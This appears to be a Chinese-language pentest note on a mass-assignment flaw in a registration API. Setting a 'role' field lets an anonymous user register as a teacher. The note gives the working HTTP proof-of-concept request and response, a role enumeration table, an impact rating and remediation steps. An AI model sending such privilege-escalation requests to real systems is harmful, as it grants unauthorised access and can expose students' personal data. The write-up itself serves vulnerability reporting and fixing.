# 注册接口 mass assignment → 自选 TEACHER（垂直越权）

## 本质
`POST /api/auth/register` 直接把请求 JSON 绑定到 User 实体，服务端「事后补一句 if (role==ADMIN) reject」，
其余枚举值照单全收。→ 匿名者一步拿到教师身份。

## 实测请求
```http
POST /api/auth/register HTTP/1.1
Host: <HOST>:18100
Content-Type: application/json

{"username":"zs_tea_14350","password":"Passw0rd!23","email":"tea14350@example.com",
 "phone":"19900003333","role":"TEACHER"}
```
```json
HTTP/1.1 200
{"code":0,"data":{"token":"eyJhbGciOiJIUzM4NCJ9...","user":{"id":53,"role":"TEACHER"}}}
```
JWT payload：`{"sub":"53","username":"zs_tea_14350","role":"TEACHER",...}`

## 能力验证与阴性对照
```http
POST /api/classes      Authorization: Bearer <TEACHER token>
{"name":"c14350","grade":4}
→ 200 {"code":0,"data":{"id":10,"teacherId":53,"inviteCode":"B79015B0"}}

POST /api/classes      Authorization: Bearer <STUDENT token>
{"name":"s14350","grade":4}
→ 200 {"code":1,"message":"仅教师可创建班级","data":null}
```
对照成立 ⇒ 能力差异来自角色，不是接口本身免鉴权。

## 枚举矩阵（本例）
| role 值 | 结果 |
|---|---|
| 不传 | 默认 STUDENT |
| TEACHER / 2 | 通过，role=TEACHER |
| PARENT / 1 | 通过 |
| ADMIN / 3 | `{"code":1,"message":"不能注册管理员"}` |

## 影响面评估（写报告用）
教师侧能力清单要从 OpenAPI/前端路由反查，常见有：创建/管理班级、查看班级成员（姓名/学号/手机）、
发布作业与题目、导出成绩。若能读到**跨班级**成员 → 数据泄露；能改题库 → 内容完整性。
本例实测仅「创建班级」+「教师可见成员」，故定 medium；若能读到他人学生 PII，应升 high。

## 修复方向
- 服务端注册时**丢弃** role/roles/isAdmin 等权限字段，一律服务端赋默认角色；
- 用 DTO 白名单（@JsonIgnoreProperties 不够，要显式白名单字段）；
- 角色变更走独立的管理员审批接口。